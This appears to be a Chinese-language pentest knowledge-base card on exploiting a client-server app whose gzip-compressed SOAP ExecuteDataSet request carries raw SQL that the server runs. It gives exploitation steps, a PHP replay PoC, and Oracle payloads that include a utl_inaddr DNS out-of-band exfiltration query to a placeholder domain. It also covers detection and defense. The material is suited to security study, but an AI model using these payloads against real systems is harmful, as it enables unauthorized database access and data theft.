---
id: web-generic-sqli-gzip-soap-executedataset-sql-statement-replace
title: C/S 客户端 gzip 压缩 SOAP 请求里的原始 SQL 语句等长替换重放：ExecuteDataSet 接口直接执行客户端 SQL，Oracle 以 select user / utl_inaddr 带外确认
type: scenario
domain: web
path: web/generic/sqli
technique: gzip-soap-executedataset-raw-sql-equal-length-replace
tags:
- sqli
- soap
- gzip
- c-s
- oracle
- request-tamper
- sql-statement
- oob
- binary-xml
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1196
  verified_at: '2026-12-13T23:35:16+08:00'
  notes: 已对照原文全文与3张图片核对：Burp 请求解包关闭/响应解包开启、Content-Type application/x-gzip 与 1f8b 开头、内层 03 73 71 6c 长度前缀、SQL 等长 296 字节空格填充、ExecuteDataSetResponse DataSet 回显与原文一致；单案例黑盒记录，未复现
url: /docs/web/generic/sqli/web-generic-sqli-gzip-soap-executedataset-sql-statement-replace/
draft: false
kb_aliases:
- ExecuteDataSet SQL 注入
- SOAP 原始 SQL 语句参数
- gzip 请求体等长替换
- gzip 重压缩改包重放
- C/S 客户端抓包 SQL 注入
- utl_inaddr.get_host_address 带外确认
- 二进制 XML 长度前缀等长填充
---

## 一句话结论

某 C/S 架构客户端用 HTTP + 整体 gzip 压缩的 SOAP 请求与服务端交互，抓包解码后发现某查询功能的 `ExecuteDataSet` 请求里 `<sql>` 元素直接携带了一条完整 SQL 语句——服务端把它当代码执行；由于请求体是 gzip 压缩的二进制 XML，抓包工具不能自动重压缩，需要把 SQL 语句在原长度约束下等长替换（空格填充），再自行 gzip 编码后重放，即可执行任意 SQL（Oracle 下用 `select user from dual` 回显或 `utl_inaddr.get_host_address` 带外确认）。

## 原理

- **协议形态**：客户端与服务器之间是 HTTP，但请求/响应体整体 gzip 压缩（请求头 `Content-Type: application/x-gzip`，Body 以 `1f 8b` 开头）。解压后是 SOAP 信封，内容为 .NET 二进制 XML 风格编码：字符串带长度/记录前缀（例如 `03 73 71 6c` 表示长度为 3 的字符串 `sql`），XML 元素名与值以短字符串拼接。
- **漏洞根因**：SOAP 操作 `ExecuteDataSet` 接收一个 `<sql>` 元素，元素内容是一条完整 SQL（原文为跨两张表的 join 查询），服务端未做任何解析或参数化，直接交给数据库执行。这不是把用户输入拼进某条 SQL，而是**整条 SQL 由客户端提供**——等于把 SQL 执行能力暴露给客户端，业务功能本身即可被替换为任意语句（可称为 SQL 代码执行）。
- **为什么不能直接用抓包工具改**：Burp 等代理可以解码 gzip 响应（开启对应设置后也可查看解包后的请求），但发送时不会自动把修改后的明文重新 gzip 压缩，且内层二进制 XML 对字符串长度有编码——直接改字符串长度会破坏报文解析。因此需要在二进制层面等长替换：新 SQL 与原始 SQL 字节数完全一致，不足部分用空格填充（SQL 中空白不影响语义），这样所有长度字段保持有效，只需重新 gzip 压缩并更新外层 `Content-Length`。
- **压缩层级**：外层 HTTP Body = gzip(内层二进制 XML)。改包流程是「gzip 解压 → 内层 hex → 定位 SQL 字节 → 等长替换 → hex 还原 → gzip 压缩 → 按原 Content-Type 发送」。
- **确认方式**：若接口把查询结果以 DataSet/XML 回显（本例如此），直接 `select user from dual` 就能在响应中看到数据库用户名；若结果不可见，可用 Oracle 的 `utl_inaddr.get_host_address` 触发 DNS 解析做带外确认（`utl_http` 等同理），或布尔/时间盲注。

## 触发条件

- 客户端为 C/S 架构且通过 HTTP 与服务端通信，请求体整体 gzip 压缩，抓包工具默认不自动重压缩请求。
- 业务请求中存在把完整 SQL 语句作为参数（如 `<sql>` 元素）传给服务端的接口，服务端直接执行。
- 能定位请求体中 SQL 的字节位置并构造等长替换语句；外层可自行重压缩（脚本或代理插件）。
- 数据库为 Oracle（`select user from dual`、`utl_inaddr`）；其他数据库换对应探测语句。
- 仅对授权目标测试。

## 利用步骤

1. 在虚拟机/测试机运行客户端，把系统代理指向抓包工具，逐个业务功能操作并抓取全部交互流量。
2. 对疑似含 SQL 的请求开启 gzip 解包查看；发现 `ExecuteDataSet` 请求的 `<sql>` 元素携带完整 SQL 后，记录该请求的原始 gzip Body 与头部（`Content-Type: application/x-gzip`）。
3. 取 Body 十六进制，`gzdecode(hex2bin)` 解压后 `bin2hex` 得到内层二进制 XML 的十六进制串，定位 `select` 等 SQL 关键字的位置。
4. 构造替换语句（如 `select user from dual`），用空格填充到与原 SQL 完全相同的字节数；把其十六进制替换进内层 hex。
5. 把内层 hex 转回二进制并 gzip 压缩，按原请求头（含新的 `Content-Length`）发送。
6. 观察响应：DataSet 回显中应出现注入语句的结果（数据库用户名）；若回显不可读，改用 `select utl_inaddr.get_host_address((select user from dual)||'.<dnslog 域名>') from dual` 触发 DNS 记录做带外确认。
7. 确认后按授权范围读取业务表/配置，避免破坏性语句。

## PoC

```php
<?php
// 1) 原始 gzip Body 存成 hex 后解码查看内层二进制 XML
$raw = hex2bin($gzip_body_hex);
echo bin2hex(gzdecode($raw));

// 2) 等长替换后的内层二进制 XML（hex），SQL 已用空格填充到原长度
$inner = hex2bin($inner_hex_with_payload);
$body  = gzencode($inner);

// 3) 按原协议重发
$ch = curl_init('http://<target>/TdsWebService/OracleDeveloperSVC.svc');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $body);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
    'Content-Type: application/x-gzip',
    'Accept-Encoding: gzip, deflate',
    'Content-Length: ' . strlen($body),
));
$resp = curl_exec($ch);
echo gzdecode($resp);   // 响应同样 gzip，解压查看 DataSet 结果
```

```text
内层 XML 中 SQL 片段（示意）：
  <sql>select a.* from t1 a INNER JOIN t2 b ... where a.ncompanyid = <id> </sql>
替换为（等长，空格填充）：
  <sql>select user from dual                                                            </sql>
响应 DataSet 中出现数据库用户名；带外确认：
  <sql>select utl_inaddr.get_host_address((select user from dual)||'.<dnslog>') from dual</sql>
```

## 变体与关联

- **等长替换的变体**：字符串长度字段可更新时（自写脚本改长度前缀）无需等长；二进制 XML 之外，protobuf/自定义 TLV 等带长度字段的协议同理——要么改长度字段，要么等长填充。
- **压缩格式变体**：deflate（`Content-Encoding: deflate`）、gzip 作为 `Content-Encoding` 而非 Content-Type 时，改包思路相同。
- **带外通道**：Oracle `utl_inaddr`/`utl_http` 的 DNS/HTTP 带外取数细节见 [[web-generic-sqli-oracle-utl-http-httpuritype-oob]] 与 [[web-generic-sqli-dnslog-oob-exfiltration]]；错误回显见 [[web-generic-sqli-error-based-extraction]]。
- **关联**：[[web-generic-sqli-whitelisted-runsql-endpoint-unauth-arbitrary-sql]]（另一类"接口直执行 SQL"的形态：参数化接口暴露 SQL 控制台；本卡是 C/S SOAP 把整句 SQL 作为业务参数）。

## 检测与防御

- **设计**：服务端不得接受客户端提交的完整 SQL；`ExecuteDataSet` 这类"通用查询"接口应改为固定查询 + 参数绑定（`OracleCommand.Parameters`），并对返回列做白名单。
- **网关/WAF**：对 gzip 请求体先解压再检测 SQL 关键字（`select`、`from dual`、`utl_`、`dbms_` 等），否则压缩会绕过基于明文的规则；校验内层长度字段与实际字符串一致。
- **数据库**：业务账号最小权限，回收 `utl_inaddr`、`utl_http` 等包的 PUBLIC 执行权限；限制出站 DNS/HTTP，降低带外通道可用性。
- **检测**：同一客户端短时间内发送结构相同但 SQL 内容不同的请求；响应 DataSet 结构与业务不符；数据库审计日志出现 `from dual`、`utl_inaddr`、`dbms_` 等探测语句；DNS 日志出现异常子域解析。
